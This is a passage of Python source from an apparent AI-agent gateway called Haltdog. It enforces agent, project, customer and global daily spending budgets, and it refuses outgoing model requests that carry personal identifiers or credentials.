        if scope == "actor":
            await self.repo.update_actor(ctx.actor_id, paused=True, pause_reason=info.reason)
        elif scope != "project":
            sess = await self.repo.get_session(ctx.session_id) or {}
            await self.repo.update_session(ctx.session_id, status="paused", light="red",
                                           meta={**(sess.get("meta") or {}), "pause_reason": info.reason})
        await self.repo.add_action({"session_id": ctx.session_id, "actor_id": ctx.actor_id, "kind": "pause",
                                    "by": "rule", "reason": info.reason, "rule_id": info.rule_id, "saved_usd": 0.0,
                                    "latency_ms": round(ctx.gate_ms, 3)})
        await self.repo.audit("rule", "paused", {"session": ctx.session_id, "rule": info.rule_id,
                                                 "reason": mask(info.reason, limit=300), "policy": ctx.guard.version()})
        summary = row["summary"] if row is not None else f"Paused: {info.reason}"
        self.spawn(self.send_alert(self._gate_alert(ctx, "paused", label, info.rule_id or "", summary, info.signal_id),
                                   signal_id=info.signal_id, session_id=ctx.session_id))
        self.publish({"type": "pause", "session_id": ctx.session_id})

    def _gate_alert(self, ctx: CallContext, kind: str, label: str, rule_id: str, summary: str,
                    signal_id: str | None) -> Alert:
        return Alert(kind=kind, agent=ctx.actor_name, label=label, rule_id=rule_id,
                     rule_name=RULES.get(rule_id, {}).get("name", rule_id), summary=summary,
                     session_id=ctx.session_id, signal_id=signal_id,
                     spent_usd=self.engine.state(ctx.session_id).total_cost, saved_usd=0.0,
                     kill_ms=round(ctx.gate_ms, 3) if kind == "paused" else None,
                     dashboard_url=f"{self.settings.dashboard_url}/sessions/{ctx.session_id}", project=ctx.project,
                     customer_reply=ctx.guard.customer_reply if kind == "paused" else "")

    def _held(self, actor_id: str, project: str | None) -> tuple[float, float, float, float]:
        """US$ set aside for calls of this agent, and of this project, still on their way: what they are likely
        to cost, then the most they can cost."""
        now = time.monotonic()
        while self.holds:
            first = next(iter(self.holds.values()))
            if first[4] > now:
                break
            self.holds.popitem(last=False)
        a = sum(v[2] for v in self.holds.values() if v[0] == actor_id)
        p = sum(v[2] for v in self.holds.values() if project and v[1] == project)
        wa = sum(v[3] for v in self.holds.values() if v[0] == actor_id)
        wp = sum(v[3] for v in self.holds.values() if project and v[1] == project)
        return a, p, wa, wp

    _FIRST_CALL_WAIT_S = 120.0
    _UNSAID_OUTPUT = 32_000  # output tokens assumed when a call does not say how many it may write
    # D4B2-P1-04: counting such calls at 32,000 tokens (US$0.32 each with gpt-4o) refused 87% of a burst while 3% of
    # the budget was spent. The count stays (AUD-03: a call that does not say can write that much); far below the
    # budget, a call refused only for the calls on their way now waits for one of them instead
    _SETTLE_WAIT_S = 20.0
    _FAR_BELOW = 0.5

    def _budgeted(self, ctx: CallContext) -> tuple[float, float]:
        """The agent's and the project's daily budgets that stop calls (0 when there is none, or it only alerts)."""
        g = ctx.guard
        agent_budget = g.daily_budget_usd if ("B01" not in g.disabled_rules and self._mode(g, "B01") == "enforce") else 0
        project_budget = (self.project_budget(ctx.project) if ctx.project and "B05" not in g.disabled_rules
                          and self._mode(g, "B05") == "enforce" else 0.0)
        return float(agent_budget or 0), float(project_budget or 0)

    def global_budget_today(self) -> float:
        """The total for all agents today: the setting, plus what a person added for today only (D4B1-P1-04)."""
        budget = float(self.settings.global_daily_budget_usd or 0.0)
        if budget <= 0:
            return 0.0
        day, extra = self.global_bonus
        return budget + (extra if day == self.budget_day()[0] else 0.0)

    def _global_budget(self) -> float:
        """B06, what all agents together may spend today; 0 when there is none or it only alerts. Its switch and
        mode are those of agents in general: an agent's own sheet cannot take itself out of it."""
        budget = self.global_budget_today()
        if budget <= 0:
            return 0.0
        g = self.guardrails_for("")
        return budget if "B06" not in g.disabled_rules and self._mode(g, "B06") == "enforce" else 0.0

    def _global_spent(self) -> float:
        return sum(self.cost_today.values())

    _UNSURE = 4  # how far off the estimate for an agent whose calls have no cost yet may be

    def _near_budget(self, ctx: CallContext) -> bool:
        """This call, at four times its estimate, would take the calls on their way past a budget."""
        agent_budget, project_budget = self._budgeted(ctx)
        try:
            est = self._estimate(ctx) * self._UNSURE
        except Exception:  # noqa: BLE001 - an unknown price holds nothing
            return False
        held_a, held_p, _wa, _wp = self._held(ctx.actor_id, ctx.project)
        if agent_budget > 0 and self.cost_today.get(ctx.actor_id, 0.0) + held_a + est > agent_budget:
            return True
        gb = self._global_budget()
        if gb > 0 and self._global_spent() + sum(v[2] for v in self.holds.values()) + est > gb:
            return True
        if any(b.spent_usd + sum(v[2] for v in self.holds.values() if b.key in v[6]) + est > b.budget_usd
               for b in self._shared(ctx)):
            return True
        return project_budget > 0 and self.cost_today_project.get(ctx.project or "", 0.0) + held_p + est > project_budget

    async def _first_calls_wait(self, ctx: CallContext) -> None:
        """Near its budget, an agent whose calls' cost is not known yet sends them one at a time, until the first
        is counted (AUD-03): twenty calls at once that do not say how much they may write could each cost far more
        than the request suggests. Far from the budget nothing waits. Each call waits at most two minutes, then
        goes on to the budget check, which counts what the calls on their way are likely to cost."""
        own = any(self._budgeted(ctx))
        everyone = self._global_budget() > 0
        if not (own or everyone) or (ctx.actor_id in self.counted and not everyone):
            return
        deadline = time.monotonic() + self._FIRST_CALL_WAIT_S
        # D4B1-P1-02: under the total budget the wait covers every agent, not only this one. An agent whose calls
        # have a cost still waits, near the total, for other agents' first calls whose cost is not known yet.
        while self._unknown_ahead(ctx) and self._near_budget(ctx):
            left = deadline - time.monotonic()
            if left <= 0:
                return
            turn = self._turns.setdefault(self._ANY_TURN, asyncio.Event())
            try:
                await asyncio.wait_for(turn.wait(), timeout=left)
            except asyncio.TimeoutError:
                return

    _ANY_TURN = "\x00any"  # set when any call on its way is counted: waiting calls look again

    def _unknown_ahead(self, ctx: CallContext) -> bool:
        """A call on its way whose cost is not known yet shares a budget with this one: one of this agent's, or
        (AUD-13) a new agent's in the same project, or any new agent's under the total budget. Twenty new agent
        names in one project each sent their first call at once, and none of them waited for the others."""
        project_budget = self._budgeted(ctx)[1]
        all_budget = self._global_budget()
        known = ctx.actor_id in self.counted
        for v in self.holds.values():
            if v[0] == ctx.actor_id:
                if known:
                    continue  # its own calls on their way are counted at what its calls cost
                return True
            if v[0] in self.counted:
                continue
            if project_budget and ctx.project and v[1] == ctx.project or all_budget:
                return True
        return False

    def _estimate(self, ctx: CallContext) -> float:
        """What this call is likely to cost (see _costs)."""
        return self._costs(ctx)[0]

    def _costs(self, ctx: CallContext) -> tuple[float, float, float, float]:
        """(what this call is likely to cost, the most it can cost, the most its input can cost, US$ per output
        token). Likely: its input as sent and the output it asks for (32,000 tokens when it does not say), at the
        model's price; once the agent's calls have a cost, at least what one has cost lately and no more than
        twice that, so a long cached context is not counted as new. The most: every output token it asked for."""
        info = ctx.request
        out = min(info.max_output or self._UNSAID_OUTPUT, 128_000)
        tokens = max(info.input_tokens_guess or info.total_chars // 4, 1)
        times = pricing.rate(info.model, info.tier, info.geo)
        raw, _ = pricing.cost_usd(info.model, input_tokens=tokens, output_tokens=out, times=times, extra=self.price_extra)
        raw_in, _ = pricing.cost_usd(info.model, input_tokens=tokens, times=times, extra=self.price_extra)
        per_out, _ = pricing.cost_usd(info.model, output_tokens=1_000_000, times=times, extra=self.price_extra)
        per_out /= 1_000_000
        avg = self.call_cost.get(ctx.actor_id)
        typical = max(avg, min(raw, max(avg * 2, 0.0005))) if avg else raw
        # The most its input can cost is never lowered by what cheap calls cost lately (AUD-21: one US$0.001 call,
        # then ten US$0.60 calls at once, were each held at US$0.002). Only the part this task already sent, which
        # the provider reads from its cache, is counted at the cache price; new input at the full price.
        seen = min(self.seen_input.get(ctx.session_id, 0), tokens)
        if seen:
            fresh, _ = pricing.cost_usd(info.model, input_tokens=tokens - seen, cache_read_tokens=seen,
                                        times=times, extra=self.price_extra)
            worst_in = min(raw_in, fresh)
        else:
            worst_in = raw_in
        if info.cache_1h:
            worst_in *= 2  # D4B1-P2-01: all of it may be written to an hour-long cache, at twice the input price
        return typical, max(typical, worst_in + out * per_out), worst_in, per_out

    _MIN_CAPPED_OUTPUT = 1024  # a call near the end of a budget can still write a useful answer
    _SEEN_KEPT = 10_000

    def _note_input(self, ctx: CallContext) -> None:
        info = ctx.request
        self.seen_input[ctx.session_id] = max(info.input_tokens_guess or info.total_chars // 4, 0)
        self.seen_input.move_to_end(ctx.session_id)
        while len(self.seen_input) > self._SEEN_KEPT:
            self.seen_input.popitem(last=False)

    def _customer_budget(self, ctx: CallContext) -> tuple[float, tuple[str, str] | None]:
        """B03 when it stops calls: (the customer's daily budget, (agent, hashed customer)); (0, None) otherwise."""
        g = ctx.guard
        budget = float(g.customer_daily_budget_usd or 0)
        if budget <= 0 or "B03" in g.disabled_rules or self._mode(g, "B03") != "enforce":
            return 0.0, None
        who = self._customer(ctx)
        return (budget, (ctx.actor_id, who)) if who is not None else (0.0, None)

    def _far_below(self, ctx: CallContext) -> bool:
        """What was counted today is under half of every budget that stops this call: the calls on their way are
        what would pass it, if every one of them wrote all it may."""
        agent_budget, project_budget = self._budgeted(ctx)
        pairs = [(self.cost_today.get(ctx.actor_id, 0.0), agent_budget),
                 (self.cost_today_project.get(ctx.project or "", 0.0), project_budget),
                 (self._global_spent(), self._global_budget())]
        customer_budget, customer = self._customer_budget(ctx)
        if customer is not None:
            pairs.append((self.cost_today_customer.get(customer, 0.0), customer_budget))
        pairs += [(b.spent_usd, b.budget_usd) for b in self._shared(ctx)]
        return all(spent < budget * self._FAR_BELOW for spent, budget in pairs if budget > 0)

    async def _hold_budget_or_wait(self, ctx: CallContext, url: str, tg: str) -> Block | None:
        """D4B2-P1-04: far below a budget, a call refused only because of the calls on their way waits for one of
        them to be counted and looks again (at most 20 seconds), instead of being refused while most of the budget
        is left. Near a budget, or with nothing on its way, it is answered at once as before."""
        deadline = time.monotonic() + self._SETTLE_WAIT_S
        while True:
            block = self._hold_budget(ctx, url, tg)
            if block is None or not self.holds or not self._far_below(ctx):
                return block
            left = deadline - time.monotonic()
            if left <= 0:
                return block
            turn = self._turns.setdefault(self._ANY_TURN, asyncio.Event())
            try:
                await asyncio.wait_for(turn.wait(), timeout=left)
            except asyncio.TimeoutError:
                return block

    def _hold_budget(self, ctx: CallContext, url: str, tg: str) -> Block | None:
        """Refuse a call when the calls already on their way would take the agent or project past its budget;
        otherwise set this call's cost aside until it is counted.

        Near a budget the calls on their way are counted at the most they can cost, not at what the agent's
        calls cost lately (AUD-13: twenty calls at once that each wrote more than usual passed a budget
        together, and the one call that crossed it took the day to 1.51 times the budget). A call whose most
        does not fit in what is left may write only what is left pays for (never fewer than 1,024 tokens); when
        even that does not fit and other calls are on their way, it waits for them. A call with nothing else on
        its way always goes: the budget check after it is counted stops the next."""
        agent_budget, project_budget = self._budgeted(ctx)
        global_budget = self._global_budget()
        customer_budget, customer = self._customer_budget(ctx)
        shared = self._shared(ctx)
        if agent_budget <= 0 and project_budget <= 0 and global_budget <= 0 and customer_budget <= 0 and not shared:
            return None
        try:
            est, worst, worst_in, per_out = self._costs(ctx)
        except Exception:  # noqa: BLE001 - an unknown price holds nothing rather than stopping the call
            est = worst = None
        held_a, held_p, worst_a, worst_p = self._held(ctx.actor_id, ctx.project)
        agent_block = Block(f"{_BUDGET_LEAD}agent '{ctx.actor_name}' would pass its daily budget of "
                            f"{self.money(agent_budget)} with the calls it already has running. Wait for them to finish; "
                            f"a person can raise the budget at {url}{tg}.", "budget_exhausted", "B01",
                            retry_after=1)  # D3B-P1-08: it passes once those calls are counted
        project_block = Block(f"{_BUDGET_LEAD}project '{ctx.project}' would pass its daily budget of "
                              f"{self.money(project_budget)} with the calls already running. Wait for them to finish; a "
                              f"person can raise the budget at {url}/agents{tg}.", "project_budget_exhausted", "B05",
                              retry_after=1)
        # (spent, likely on the way, most on the way, budget, the refusal)
        checks = []
        if agent_budget > 0:
            checks.append((self.cost_today.get(ctx.actor_id, 0.0), held_a, worst_a, agent_budget, agent_block))
        if project_budget > 0:
            checks.append((self.cost_today_project.get(ctx.project or "", 0.0), held_p, worst_p, project_budget,
                           project_block))
        if global_budget > 0:
            global_block = Block(f"{_BUDGET_LEAD}all agents together would pass today's total budget of "
                                 f"{self.money(global_budget)} with the calls already running. Wait for them to finish; a "
                                 f"person can raise it at {url}/settings{tg}.", "global_budget_exhausted", "B06",
                                 retry_after=1)
            checks.append((self._global_spent(), sum(v[2] for v in self.holds.values()),
                           sum(v[3] for v in self.holds.values()), global_budget, global_block))
        if customer is not None:
            # B03 (AUD-22): one customer's calls at once are counted together, like an agent's
            mine = [v for v in self.holds.values() if v[5] == customer]
            checks.append((self.cost_today_customer.get(customer, 0.0), sum(v[2] for v in mine),
                           sum(v[3] for v in mine), customer_budget, Block(
                               f"{_BUDGET_LEAD}this customer would pass their daily budget of "
                               f"{self.money(customer_budget)} with agent '{ctx.actor_name}' with the calls they "
                               f"already have running. The agent keeps answering other customers. A person can "
                               f"raise it at {url}/agents{tg}. Do not retry.", "customer_budget_exhausted", "B03")))
        for b in shared:
            on_way = [v for v in self.holds.values() if b.key in v[6]]
            checks.append((b.spent_usd, sum(v[2] for v in on_way), sum(v[3] for v in on_way), b.budget_usd, Block(
                f"{_BUDGET_LEAD}{b.label} would pass today's budget of {self.money(b.budget_usd)} with the calls "
                f"already running. Wait for them to finish; a person can raise it at {url}{tg}.",
                "shared_budget_exhausted", "B05", retry_after=1)))
        for spent, held, _most, budget, block in checks:
            if spent + held >= budget:
                return block  # the calls on their way already reach the budget
        if est is None or worst is None:
            return None
        room, block = min(((budget - spent - most, block) for spent, _h, most, budget, block in checks),
                          key=lambda x: x[0])
        if worst > room and ctx.billing != "local" and per_out > 0:
            alone = all(most <= 0 for _s, _h, most, _b, _bl in checks)
            cap = int((room - worst_in) / per_out)
            if cap < self._MIN_CAPPED_OUTPUT:
                if not alone:
                    return block
                cap = self._MIN_CAPPED_OUTPUT  # the call that crosses the budget: a short answer, then the stop
            if not ctx.request.max_output or cap < ctx.request.max_output:
                ctx.cap_output = cap
                worst = worst_in + cap * per_out
                est = min(est, worst)
        self._hold_seq += 1
        ttl = float(self.settings.upstream_timeout_s or 600) + 30
        self.holds[self._hold_seq] = (ctx.actor_id, ctx.project, est, worst, time.monotonic() + ttl, customer,
                                      frozenset(b.key for b in shared))
        ctx.held = (self._hold_seq, est)
        while len(self.holds) > 10_000:
            self.holds.popitem(last=False)
        return None

    def count_unread(self, ctx: CallContext | None) -> None:
        """The client hung up before reading a whole answer: the provider still writes it and charges for it, so
        the call's likely cost is counted rather than nothing. Hanging up early is no way round a budget."""
        if ctx is not None and ctx.held is not None and ctx.billing != "local":
            cost = ctx.held[1]
            self.cost_today[ctx.actor_id] = self.cost_today.get(ctx.actor_id, 0.0) + cost
            if ctx.project:
                self.cost_today_project[ctx.project] = self.cost_today_project.get(ctx.project, 0.0) + cost
            self._count_customer(ctx, cost)  # AUD-22: a customer hanging up early is no way round theirs either
            self._tell_spend(ctx, cost)
        self.release_hold(ctx)

    def release_hold(self, ctx: CallContext | None) -> None:
        if ctx is not None and ctx.held is not None:
            self.holds.pop(ctx.held[0], None)
            ctx.held = None
            for key in (ctx.actor_id, self._ANY_TURN):
                turn = self._turns.pop(key, None)
                if turn is not None:
                    turn.set()  # calls waiting for a first call to be counted look again

    _CUSTOMERS_KEPT = 50_000

    @staticmethod
    def _customer(ctx: CallContext) -> str | None:
        """Who the agent is talking to, hashed: the id itself is never kept."""
        who = getattr(ctx.request, "customer", "") or ""
        return sha(f"{ctx.actor_id}|{who}", 16) if who else None

    def _count_customer(self, ctx: CallContext, cost: float) -> SignalDraft | None:
        budget = ctx.guard.customer_daily_budget_usd
        who = self._customer(ctx)
        if who is None or (budget <= 0 and not self.cost_today_customer):
            return None
        key = (ctx.actor_id, who)
        before = self.cost_today_customer.get(key, 0.0)
        self.cost_today_customer[key] = before + cost
        while len(self.cost_today_customer) > self._CUSTOMERS_KEPT:
            self.cost_today_customer.pop(next(iter(self.cost_today_customer)))
        if budget > 0 and before < budget <= before + cost:
            return SignalDraft("B03", CRITICAL, f"One customer of '{ctx.actor_name}' reached their daily budget of "
                               f"{self.money(budget)}; only that customer is refused, the agent keeps answering others",
                               scope="customer")
        return None

    def _customer_block(self, ctx: CallContext, url: str, tg: str) -> Block | None:
        g = ctx.guard
        budget = g.customer_daily_budget_usd
        if budget <= 0 or "B03" in g.disabled_rules or self._mode(g, "B03") != "enforce":
            return None
        who = self._customer(ctx)
        if who is None or self.cost_today_customer.get((ctx.actor_id, who), 0.0) < budget:
            return None
        return Block(f"{_BUDGET_LEAD}this customer reached their daily budget of {self.money(budget)} with agent "
                     f"'{ctx.actor_name}'. The agent keeps answering other customers. It starts again at midnight "
                     f"UTC, or a person can raise it at {url}/agents{tg}. Do not retry.",
                     "customer_budget_exhausted", "B03")

    def _shared(self, ctx: CallContext) -> list[Any]:
        """The add-ons' budgets this call counts toward (none in Watch only, or when B05 only alerts)."""
        if not self.shared_budgets or ctx.billing == "local":
            return []
        g = self.guardrails_for("")  # an agent's own sheet cannot take itself out of one
        if "B05" in g.disabled_rules or self._mode(g, "B05") != "enforce":
            return []
        out: list[Any] = []
        for ask in self.shared_budgets:
            try:
                out += ask(ctx)
            except Exception:  # noqa: BLE001 - an add-on's bug leaves Haltdog's own budgets
                log.exception("a shared budget could not be read")
        return out

    def _shared_block(self, ctx: CallContext, url: str, tg: str) -> Block | None:
        for b in self._shared(ctx):
            if b.spent_usd >= b.budget_usd:
                return Block(f"{_BUDGET_LEAD}{b.label} reached today's budget of {self.money(b.budget_usd)}. Others "
                             f"keep running. It starts again at {self.midnight_words()}, or when a person raises it at "
                             f"{url}{tg}. Do not retry.", "shared_budget_exhausted", "B05")
        return None

    def _tell_spend(self, ctx: CallContext, cost: float) -> None:
        for listener in self.spend_listeners:
            try:
                listener(ctx, cost)
            except Exception:  # noqa: BLE001 - an add-on's bookkeeping must never stop a call
                log.exception("an add-on could not count a call's cost")

    def _budget_block(self, actor_id: str, actor_name: str, project: str | None, g: Guardrails, url: str,
                      tg: str) -> Block | None:
        gb = self._global_budget()
        if gb > 0 and self._global_spent() >= gb:
            return Block(f"{_BUDGET_LEAD}all agents together reached today's total budget of {self.money(gb)}, so every "
                         f"agent is stopped, under any name. It starts again at {self.midnight_words()}, or when a person raises "
                         f"it at {url}/settings{tg}. Do not retry.", "global_budget_exhausted", "B06")
        if project:
            budget = self.project_budget(project)
            if budget > 0 and self.cost_today_project.get(project, 0.0) >= budget \
                    and "B05" not in g.disabled_rules and self._mode(g, "B05") == "enforce":
                return Block(f"{_BUDGET_LEAD}project '{project}' reached its daily budget of {self.money(budget)}. "
                             f"Other projects keep running. It stays stopped until {self.midnight_words()}, or until a person "
                             f"raises the budget at {url}/agents{tg}. Do not retry.", "project_budget_exhausted", "B05")
        if g.daily_budget_usd > 0 and self.cost_today.get(actor_id, 0.0) >= g.daily_budget_usd \
                and "B01" not in g.disabled_rules and self._mode(g, "B01") == "enforce":
            return Block(f"{_BUDGET_LEAD}agent '{actor_name}' reached its daily budget of "
                         f"{self.money(g.daily_budget_usd)}. It stays stopped until {self.midnight_words()}, or until a person raises "
                         f"the budget at {url}{tg}. Do not retry.", "budget_exhausted", "B01")
        return None

    async def personal_data_check_raw(self, headers: Any, body: bytes) -> Block | None:
        """X09 when the rest of the gate failed before it knew the call (fail-open, no call context): the request
        as sent is still checked, fail-closed, whenever X09 is in Protect for the agent it names or for agents in
        general (D3-P0-02). Anything that cannot be checked is refused; never raises."""
        try:
            named = clean_name(headers.get(f"{brand.HEADER_PREFIX}agent")) if headers is not None else ""
            guards = [self.guardrails_for(self.agent_id(named))] if named else []
            guards.append(self.guardrails_for(""))
            on = [g for g in guards if "X09" not in g.disabled_rules and self._mode(g, "X09") == "enforce"]
            # AUD-23: X01 in Protect never lets a credential out either; without a call context there is no table
            # to replace it with a placeholder, so a request that holds one is refused
            secrets = any(self._secrets_out(g) for g in guards)
        except Exception:  # noqa: BLE001 - cannot tell whether it is on: refuse rather than send unchecked
            log.exception("personal data check could not start; refusing the call (fail-closed)")
            return Block(f"{brand.NAME} could not check this request for personal identifiers, so nothing was sent. "
                         f"Try again in a moment.", "watchdog_unavailable", "X09")
        if not on and not secrets:
            return None
        found = ""
        rule = "X09" if on else "X01"
        try:
            # D4B2-P0-08: a gzip, deflate or Brotli body, or bytes that are not text, can't be read, so it is
            # refused rather than sent unchecked
            enc = str(headers.get("content-encoding") or "").strip().lower() if headers is not None else ""
            outgoing = ""
            if enc and enc != "identity":
                found = f"a compressed body (Content-Encoding: {enc[:20]}) it cannot read"
            else:
                try:
                    outgoing = Pseudonyms.readable_text(body, pieces=bool(on), split=bool(on))
                except (ValueError, RecursionError):
                    # D5-N2: X09 refuses a body it can't read as JSON (a form, UTF-16 in a multipart part, base64) when
                    # the gate works, so it does here too; empty bodies hold nothing
                    if on and body.strip():
                        found = self._unread_body(body, all(g.only_replaces for g in on))
                    try:
                        outgoing = body.decode("utf-8").replace("\x00", "")
                    except UnicodeDecodeError:
                        found = "data it could not read"
            if not found and any(not g.only_replaces for g in on) and getattr(self.settings, "personal_id_media", "refuse") == "refuse" \
                    and Pseudonyms.media_count(body):
                found = "an attachment it cannot read for personal IDs"
            if found:
                pass
            elif len(outgoing) > self._ID_SCAN_LIMIT:
                found = "more text than it can check in one call"
            else:
                def scan() -> list[str]:
                    with within(self._ID_SCAN_SECONDS):
                        ids = find_personal_ids(outgoing, self._ID_SCAN_LIMIT) if on else []
                        if secrets and secret_spans(outgoing, self._ID_SCAN_LIMIT):
                            ids.append("credential")
                    return ids

                ids = await asyncio.to_thread(scan) if len(outgoing) > self._ID_SCAN_INLINE else scan()
                if ids == ["credential"]:
                    rule = "X01"
                found = listed(ids)
        except TooSlow:
            found = self._TOO_SLOW
        except Exception:  # noqa: BLE001
            log.exception("personal data check failed; refusing the call (fail-closed)")
            found = "data it could not check"
        if not found:
            return None
        self.stats["personal_data_blocked"] = self.stats.get("personal_data_blocked", 0) + 1
        # D4B2-P2-04: a key alone is a credential leak (X01), not personal data (X09)
        return Block(self._not_sent(found), "credential_leak" if rule == "X01" else "personal_data", rule, detail=found)

    def _secrets_out(self, g: Guardrails) -> bool:
        """X01 in Protect: credentials in a call are swapped for placeholders before it leaves (D3-P0-03)."""
        return "X01" not in g.disabled_rules and self._mode(g, "X01") == "enforce"

    async def personal_data_check(self, ctx: CallContext) -> Block | None:
        """X09 when it is on in Protect for this agent, and X01's credential placeholders; never raises."""
        try:
            g = ctx.guard
            secrets = self._secrets_out(g)
            ids = "X09" not in g.disabled_rules and self._mode(g, "X09") == "enforce"
        except Exception:
            return None
        replace = ids and getattr(g, "personal_id_action", "refuse") == "replace"
        if secrets or replace:
            # one table per agent, project and task (AUD-06): another agent naming the same task id gets its own
            # table, so it cannot send [TFN_1] and read back this task's number
            ctx.pseudo = self.pseudonyms.for_task(f"{ctx.actor_id}\x00{ctx.project or ''}\x00{ctx.session_id}")
            ctx.pseudo.ids = replace
            ctx.pseudo.secrets = secrets
        if not ids or replace:
            # Watch only and Alert only: attachments go unread, and the task says so. With placeholders they are held
            # like in a refusal (AUD-54): what can't be read can't be replaced. Not in Watch only, nor for a model on this
            # computer, which the picture never leaves
            holds = ids and self._holds_files(ctx)
            found = ""
            if "X09" not in g.disabled_rules and ctx.raw_body is not None:
                try:
                    found = self._unread_media(ctx, warn_only=not holds)
                except Exception:  # noqa: BLE001 - a note must never stop a call
                    log.exception("could not look for unread attachments")
                    found = "data it could not check" if holds else ""
                if not ids:
                    self._note_upload(ctx)
            return self._kept_back(found) if found else None
        return await self._personal_data_gate(ctx)

    def _holds_files(self, ctx: CallContext) -> bool:
        return not ctx.guard.only_replaces and not (ctx.billing == "local" and self.upstream_on_this_machine(ctx.provider))

    def upstream_on_this_machine(self, provider: str) -> bool:
        """The provider's address is this computer (127.0.0.1, ::1, localhost, or the Docker host from a container)."""
        import ipaddress
        from urllib.parse import urlparse
        cfg = self.settings.providers.get(provider)
        host = (urlparse(getattr(cfg, "base_url", "") or "").hostname or "").lower() if cfg else ""
        if not host:
            return False
        if host in ("localhost", "host.docker.internal") or host.endswith(".localhost"):
            return True
        try:
            return ipaddress.ip_address(host).is_loopback
        except ValueError:
            return False

    _ID_SCAN_LIMIT = 5_000_000  # characters of new content per call; a bigger call is refused, not half-checked
    _ID_SCAN_SECONDS = 3.0  # of the processor's time for each look at a call: a text that takes longer counts as one that can't be read (AUD-76)
    _TOO_SLOW = "text written in so many codes that it can't be checked in time"
    _ID_SCAN_INLINE = 64_000  # about 15 ms; bigger content is scanned off the event loop so other calls keep moving

    async def _personal_data_gate(self, ctx: CallContext) -> Block | None:
        """X09 in Protect: refuse a call that would send a personal identifier, before it leaves.

        Fail-closed, unlike the rest of the gate: a call that cannot be checked is refused too."""
        req = ctx.request
        try:
            if ctx.raw_body is not None:
                # All of it: the system prompt, every message and every tool result. Older turns were checked
                # when they were new, but a client can send a conversation Haltdog never saw.
                try:
                    with within(self._ID_SCAN_SECONDS):
                        outgoing = Pseudonyms.readable_text(ctx.raw_body, pieces=True, split=True)
                except TooSlow:
                    raise
                except (ValueError, RecursionError):
                    found = self._unread_body(ctx.raw_body, not self._holds_files(ctx), ctx) if ctx.raw_body.strip() else ""
                    return self._kept_back(found) if found else None
            else:
                outgoing = req.new_user_text + "\n" + "\n".join(r.text for r in req.tool_results)
            if len(outgoing) > self._ID_SCAN_LIMIT:
                found = "more new text than it can check in one call"
            else:
                def scan() -> list[str]:
                    with within(self._ID_SCAN_SECONDS):
                        return find_personal_ids(outgoing, self._ID_SCAN_LIMIT)

                found = listed(await asyncio.to_thread(scan) if len(outgoing) > self._ID_SCAN_INLINE else scan())
            if not found and ctx.raw_body is not None:
                found = self._unread_media(ctx)
        except TooSlow:
            found = self._TOO_SLOW
        except Exception:
            log.exception("personal data check failed; refusing the call (fail-closed)")
            found = "data it could not check"
        return self._kept_back(found) if found else None

    def _kept_back(self, found: str) -> Block:
        self.stats["personal_data_blocked"] = self.stats.get("personal_data_blocked", 0) + 1
        return Block(self._not_sent(found), "personal_data", "X09", detail=found)

    @staticmethod
    def _not_sent(found: str) -> str:
        """What the agent, and the person who reads its error, is told: what was found, why it stops the call, what to do."""
        start = f"{brand.NAME} kept this request from the model: it contains {found}. Nothing was sent. "
        if "not JSON" in found:
            return start + (f"Why: personal IDs are being kept from the model (rule X09), and {brand.NAME} reads requests in JSON only, so it can't tell "
                            f"whether one stands in this. Send the text in a JSON request instead. Do not retry the same request.")
        if "attachment" not in found:
            return start + "Remove or mask it, then send again. Do not retry the same request."
        return start + (
            f"Why: personal IDs are being kept from the model (rule X09), and {brand.NAME} can't see whether one stands in a picture, "
            f"a PDF or another file that is not plain text, so it refuses all of them, also a file without any. Send the text instead of "
            f"the file. To let such files through, the person who manages {brand.NAME} can set personal_id_media to warn: in the dashboard, Settings > Privacy, "
            f"switch off \"Refuse attachments when personal IDs are kept from the model\"; or put personal_id_media: warn in the "
            f"configuration file, or {brand.ENV_PREFIX}PERSONAL_ID_MEDIA=warn in the environment. A number in a picture or a compressed "
            f"PDF then goes out unseen, and a number that can be read is still refused. (Setting rule X09 itself to \"Alert only\", on the Rules page, is "
            f"something else: everything goes, readable numbers too, and {brand.NAME} only says so.) Do not retry the same request.")

    _MEDIA_NOTED_KEPT = 5_000

    def _unread_body(self, body: bytes, warn_only: bool = False, ctx: CallContext | None = None) -> str:
        """Why X09 keeps back a request that is no JSON: a file sent by itself or as an upload (multipart/form-data) counts as an
        attachment, so with personal_id_media "warn" it goes, once the text that can be read in it was looked through."""
        if not Pseudonyms.is_upload(body):
            return "a body that is not JSON"
        with within(self._ID_SCAN_SECONDS):
            if len(body) > self._UPLOAD_LIMIT:
                return "a file upload too big to look through"
            ids = Pseudonyms.ids_in_upload(body)
        if ids:
            return listed(ids)
        what = "1 attachment (a file upload) it cannot read for personal IDs"
        if not warn_only and getattr(self.settings, "personal_id_media", "refuse") == "refuse":
            return what
        if ctx is not None:
            self._note_unread(ctx, what)
        return ""

    _UPLOAD_LIMIT = 50_000_000

    def _note_upload(self, ctx: CallContext) -> None:
        """P12-M11-1: Alert only and Watch only, a file that is uploaded (multipart/form-data) or sent by itself: the call goes, and the task
        says what was not checked, or which numbers stood in it. Looked through in the background, so the call never waits for it."""
        body = ctx.raw_body or b""
        if body.strip() and body.lstrip()[:1] not in (b"{", b"[") and not Pseudonyms.is_json(body):
            self.spawn(self._look_in_upload(ctx, body, self._mode(ctx.guard, "X09")))

    async def _look_in_upload(self, ctx: CallContext, body: bytes, mode: str) -> None:
        def ids() -> list[str]:
            with within(self._ID_SCAN_SECONDS):
                return Pseudonyms.ids_in_upload(body)

        try:
            kinds = [] if len(body) > self._UPLOAD_LIMIT else await asyncio.to_thread(ids)
        except Exception:  # noqa: BLE001 - too slow, or not to be read: the note below says that it was not checked
            kinds = []
        if not kinds:
            what = "1 attachment (a file upload)" if Pseudonyms.is_upload(body) else "a body that is not JSON"
            self._note_unread(ctx, f"{what} it cannot read for personal IDs", "")
            return
        key = f"{ctx.session_id}\x00{','.join(kinds)}"
        if key in self.media_noted:
            return  # told already, for this task
        self._media_told(key)
        disposition = "shadow" if mode == "shadow" else "alerted"
        row = {"id": new_id("sg_"), "created_ms": now_ms(), "session_id": ctx.session_id, "step_id": None, "actor_id": ctx.actor_id,
               "label": RULES["X09"]["label"], "rule_id": "X09", "severity": CRITICAL, "source": "rule", "suspected": False,
               "summary": f"Sent to the model in a file upload: {', '.join(kinds)}", "evidence": None, "disposition": disposition, "feedback": None}
        self._enqueue(("call", lambda: self._persist_gate_signal(ctx, row, disposition)))

    def _unread_media(self, ctx: CallContext, warn_only: bool = False) -> str:
        """D4B2-P1-06: images, PDFs, audio and other files in a call are sent without a check for personal IDs. With
        personal_id_media "refuse" (the default) the call is kept back; otherwise the task records it once, so nobody takes the
